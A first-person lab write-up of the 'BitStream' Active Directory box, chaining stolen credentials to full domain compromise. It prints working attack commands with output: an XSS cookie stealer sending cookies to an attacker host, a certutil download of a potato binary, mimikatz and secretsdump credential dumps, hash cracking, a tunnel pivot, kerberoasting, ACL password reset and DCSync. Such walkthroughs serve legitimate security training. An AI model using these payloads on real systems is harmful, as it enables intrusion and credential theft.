# Hack Smarter: BitStream (Easy) Writeup

> Platform: Hack Smarter Labs · Difficulty: Easy · Type: Active Directory · Completed: Dec 2026

BitStream is a multi-subnet AD box rated Easy, and that rating is honest about the hacking but not about the length. Nothing in here is a real exploit. It's just one looted credential pointing at the next one, over and over, across three subnets. The thing that actually ate my time wasn't any of the attacks, it was file transfers. I lost a fight with nearly every single one between the SQL box and the DC. I've left all of that in the writeup on purpose, because if I cleaned it up it'd read like the whole thing went smooth, and it did not.

## 0. Lay of the land

They hand you a VPN config and that's it. One line in the brief is worth keeping in your back pocket though: Defender only lives on the DC. So everywhere else I can be as loud as I like and nobody's listening, right up until the final hop. Five hosts, three subnets.

| Host | IP | Subnet | Role |
|------|----|--------|------|
| web.bitstream.hsm | 10.0.0.5 | EXT | Linux, Node.js web |
| sql.bitstream.hsm | 10.0.1.7 | 2 | MSSQL / Windows |
| share.bitstream.hsm | 10.0.1.5 | 2 | File server |
| wkst.bitstream.hsm | 10.0.1.6 | 2 | Workstation |
| dc01.bitstream.hsm | 10.0.2.5 | 3 | Domain Controller |

The routing is what caught me out a couple hours in. The VPN gives you EXT and Subnet 2 right off the bat, but Subnet 3 is filtered, so the DC is just flat-out unreachable from Kali. You have to pivot through a box in Subnet 2 to even touch it. I figured this out the hard way, sitting there confused about why the DC wasn't answering anything, so, saving you that: now you know before I did.

## 1. Recon

Full port scan on the edge box to start. `-Pn` because I never trust ping to tell me the truth, and a fat min-rate because it's a lab and I have no patience.

```
nmap -Pn -p- --min-rate 2000 -sV 10.0.0.5

Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-23 11:04 EST
Nmap scan report for web.bitstream.hsm (10.0.0.5)
Host is up (0.21s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Node.js Express framework
Service Info: OS: Linux
```

And then I immediately blew twenty minutes, nobody to blame but me. I'd skimmed somebody else's BitStream writeup before I started, theirs kicked off on a Windows box, so my brain was already in SMB-land and I was happily jabbing at 445, a port that isn't even open here. Then I actually sat down and read my own scan. It's Linux. SSH and a node app, end of list. Read your own scan, not some blog, a lesson this box made me learn roughly three times over.

## 2. Stored XSS → stealing a session

There's a "Get a Quote" form on the site, and whatever you drop in it gets opened later by some admin account. So: stored XSS with a bot on the other end. Stood up a listener and fed the form a cookie stealer. Payload was `<img src=x onerror="new Image().src='http://10.8.0.2:8000/c?'+document.cookie">`.

```
python3 -m http.server 8000

Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.0.0.5 - - [23/Dec/2026 11:31:07] "GET /c?session_id=ba7f0a6f-9d12-4e55-a0f1-77c2e1bb90de" 404 -
```

Nothing on the first go. I sat glaring at a silent listener for a few minutes, convinced the filter had eaten it. It hadn't. I'd typed the tag as `<img scr=x>`, `scr` instead of `src`, so `onerror` never had a reason to fire. I'd also wasted an earlier shot on a bare `<script>` tag, which their filter does strip out, but the `img onerror` trick strolls right past it. Fixed my typo and the bot came knocking with the cookie.

Then, naturally, I did a second dumb thing. Pasted the cookie into Cookie-Editor, named it `session`, and kept getting kicked back to the login page. It's `session_id`, not `session`. Right value, wrong name. Renamed it and `/portal` loaded straight up as `joey@bitstream.hsm`.

## 3. IDOR → SQL creds and the web flag

Messages in the portal are keyed by a plain number in the URL, `/portal/messages/<id>`, and nothing bothers to check whether a given message actually belongs to you. Textbook IDOR. So rather than click through the UI like a person, I just walked the ids with curl and my stolen cookie.

```bash
for i in $(seq 1 40); do
  echo "== $i =="
  curl -s -b "session_id=ba7f0a6f-..." http://bitstream.hsm/portal/messages/$i | grep -iE 'pass|cred|flag'
done
```

Message 27 is the winner, somebody passing off the SQL service account for the migration, with the first flag parked right underneath it.

```
curl -s -b "session_id=ba7f0a6f-..." http://bitstream.hsm/portal/messages/27

<h3>View Message 27</h3>
From: tommy@bitstream.hsm   To: jon@bitstream.hsm

Jon, here are the SQL Server service account credentials for the migration:
User: sql_svc   Pass: SQL_Svc_P@ss_99!
Flag: HSM{REDACTED}
```

So there it is, `sql_svc : SQL_Svc_P@ss_99!`. Flag's redacted here, go earn your own.

## 4. SQL box → SYSTEM

The MSSQL doesn't live on the web box, it's over on `10.0.1.7`, and that tripped me up for a sec because the host is Windows and won't answer a ping, so without `-Pn` impacket flat-out tells you the host is down and you start second-guessing creds that are perfectly good.

```
impacket-mssqlclient sql_svc:'SQL_Svc_P@ss_99!'@10.0.1.7 -Pn

Impacket v0.12.0 - Copyright 2024 Fortra
[*] Encryption required, switching to TLS
[*] INFO(SQL01): Changed database context to 'master'.
SQL (sql_svc  dbo@master)> enable_xp_cmdshell
[*] INFO(SQL01): Configuration option 'xp_cmdshell' changed to 1.
SQL (sql_svc  dbo@master)> xp_cmdshell whoami /priv
SeImpersonatePrivilege    Impersonate a client after authentication   Enabled
```

SeImpersonatePrivilege is on, and on a service account that's basically SYSTEM for free. Dragged DeadPotato over with certutil and let it do its potato thing.

```
certutil -urlcache -f http://10.8.0.2:8000/DeadPotato.exe C:\Windows\Temp\dp.exe
C:\Windows\Temp\dp.exe -cmd "whoami"

[+] Found privilege: SeImpersonatePrivilege
[+] Triggering DCOM, got a SYSTEM token
nt authority\system
```

Comes back `nt authority\system`. If you're on the question track, the MSSQL feature that hands you command exec is `xp_cmdshell`.

## 5. Credential dumping, a.k.a. the file-transfer saga

This whole section is mostly me getting beaten up by file transfers. Kicked off with the local SAM via mimikatz, which fell over on the first run because under `xp_cmdshell` you get dropped into `System32`, mimikatz goes to write its log there, gets told no, and quits. `cd /d C:\Windows\Temp` first and it stops sulking.

```
cd /d C:\Windows\Temp
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::sam" "exit"

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: <REDACTED>
```

That gives up the local admin hash, and then I lost a solid twenty minutes to a bad assumption. I took it straight at the file server with pass-the-hash, fully expecting a win, and ate `WinRMAuthorizationError` every single time. It does not travel. Local admin on that box is local admin on that box and nowhere else. The thing that actually moves is a domain cred cached on the machine.

```
nxc winrm 10.0.1.5 -u Administrator -H <localadmin_ntlm>

WINRM  10.0.1.5  5985  SHARE01  [-] bitstream\Administrator  WinRMAuthorizationError
```

So I went after the cached creds instead, which need all three hives, not just sam and system. And this is where the real slog started. Guest SMB is dead on modern Windows so my first smbserver refused to mount, the reg save for security kept dumping into the wrong folder thanks to a path typo, and the copy died on me twice before I finally had all three sitting on Kali.

```
reg save hklm\sam      C:\Windows\Temp\sam.save      /y
reg save hklm\system   C:\Windows\Temp\system.save   /y
reg save hklm\security  C:\Windows\Temp\security.save /y

impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

[*] Dumping cached domain logon information (domain/username:hash)
BITSTREAM.HSM/bob:$DCC2$10240$bob$<REDACTED>
```

Out drops bob's cached domain cred as a DCC2, and right on cue, dumb thing number three. I ran hashcat with `--show` first, saw nothing come back, and decided it hadn't cracked. `--show` only prints what's already in the pot, which was empty, because I hadn't actually run the crack yet. Dropped `--show` and it fell over in seconds.

```
hashcat -m 2100 bob.dcc2 /usr/share/wordlists/rockyou.txt

$DCC2$10240$bob$<REDACTED>:pokemon
Status...........: Cracked
Recovered........: 1/1 (100.00%) Digests
```

bob is `pokemon`. Which does me no good yet, because the DC is on the one subnet I still can't reach.

## 6. Pivoting into Subnet 3 with Ligolo-ng

Right, back to the routing mess from earlier. Subnet 3 is filtered off from Kali, but I'm still SYSTEM on the SQL box, and that thing sits in Subnet 2 and can see the DC just fine, so I tunnel through it with ligolo. Proxy and interface come up on Kali, the agent runs on the SQL box, then I add the route and check from Kali.

```
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

agent.exe -connect 10.8.0.2:11601 -ignore-cert

sudo ip route add 10.0.2.0/24 dev ligolo
nxc smb 10.0.2.5 -u bob -p 'pokemon'

SMB  10.0.2.5  445  DC01  [*] Windows Server 2022 (name:DC01) (domain:bitstream.hsm)
SMB  10.0.2.5  445  DC01  [+] bitstream.hsm\bob:pokemon
```

Green `[+]` coming back through the tunnel, and now the whole domain side is in play.

## 7. Kerberoast → eddie

bob is a complete nobody in the domain, but even a nobody is allowed to ask for service tickets. So, kerberoast.

```
nxc ldap 10.0.2.5 -u bob -p 'pokemon' --kerberoasting kerb.out

[+] Found kerberoastable user: eddie
$krb5tgs$23$*eddie$BITSTREAM.HSM$...

john --wordlist=/usr/share/wordlists/rockyou.txt kerb.out

superman         (?)     [eddie]
1g 0:00:00:03 DONE
```

Cracks to `eddie : superman`. The kerberoastable user for the track is eddie.

## 8. eddie → luisa (saved creds in Edge)

eddie can RDP the workstation, so I hopped on and went rooting around for saved logins.

```
xfreerdp /v:10.0.1.6 /u:eddie /p:'superman' /cert:ignore +clipboard
```

This is the one and only step where I had to drop into the GUI, and believe me I tried to dodge it. luisa's gitlab login is saved in Edge, so I went the clean route first, SharpDPAPI for the vault keys then SharpChrome for the logins, and SharpChrome just faceplanted.

```
SharpChrome logins

[X] AES state key has unknown/non-DPAPI encoding
```

That's Edge's app-bound encryption, and the Sharp tooling can't crack it open offline. I wrestled with it for a while, gave up, and just opened Edge's own password manager in the GUI like a normal person, where there was even a little note on the saved entry saying shared access with Luisa temporarily. Checked it against the file server.

```
nxc smb 10.0.1.5 -u luisa -p 'Lulu_Des1gn!!'

SMB  10.0.1.5  445  SHARE01  [+] bitstream.hsm\luisa:Lulu_Des1gn!!
```

luisa is `Lulu_Des1gn!!`.

## 9. luisa → james (ACL abuse)

BloodHound pulls its weight here, luisa's got `GenericAll` over james, which means I don't need his password at all, I can just hand him a new one.

```
bloodyAD --host dc01.bitstream.hsm -d bitstream.hsm -u luisa -p 'Lulu_Des1gn!!' set password james 'N3wP@ss!23'

[+] Password changed successfully!
```

luisa's right over james, for the track, is `GenericAll`.

## 10. james → svc_backup (hardcoded creds)

james gets me read access on the Scripts share, and sure enough somebody pulled the classic move and hardcoded a service account into a backup script, with a comment above it that practically introduces itself.

```powershell
nxc smb 10.0.1.5 -u james -p 'N3wP@ss!23' --shares
smbclient //10.0.1.5/Scripts -U 'james%N3wP@ss!23' -c 'get Automated-AD-Backup.ps1'

$user = "svc_backup"
$pass = "P@ssw0rd2025!"
$sec  = ConvertTo-SecureString $pass -AsPlainText -Force
wbadmin start backup -backupTarget:\\share01\Backups ...
```

So that's `svc_backup : P@ssw0rd2025!`, and the comment sitting above it says it runs in the Backup Operators context, which is exactly the kind of account that tends to come with replication rights, so I had a pretty good hunch where this was about to go.

## 11. svc_backup → Domain Admin

I took the scenic route first. Went for the Backup Operators path to pull NTDS, and the 17 MB SYSTEM hive kept corrupting itself halfway across the ligolo tunnel, because big files and tunnels genuinely despise each other. At one point I also fat-fingered `-just-dc` onto `impacket-smbclient` instead of secretsdump and sat there baffled about why that flag didn't exist. Anyway, none of the hive-wrestling mattered in the end, svc_backup has DCSync anyway, so I just replicated over DRSUAPI and skipped the files entirely.

```
impacket-secretsdump bitstream.hsm/svc_backup:'P@ssw0rd2025!'@10.0.2.5 -just-dc

[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<REDACTED>:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<REDACTED>:::
```

That drops the Administrator NT hash, pass it straight back into the DC and grab the flag.

```
evil-winrm -i dc01.bitstream.hsm -u Administrator -H <administrator_nt_hash>

*Evil-WinRM* PS C:\Users\Administrator> whoami
bitstream\administrator
*Evil-WinRM* PS C:\Users\Administrator> type ..\Desktop\root.txt
HSM{REDACTED}
```

And that's the box. Full domain compromise, and other than the potato on the SQL box there wasn't one single real exploit the whole way through, just one credential feeding the next, over and over, across three subnets.
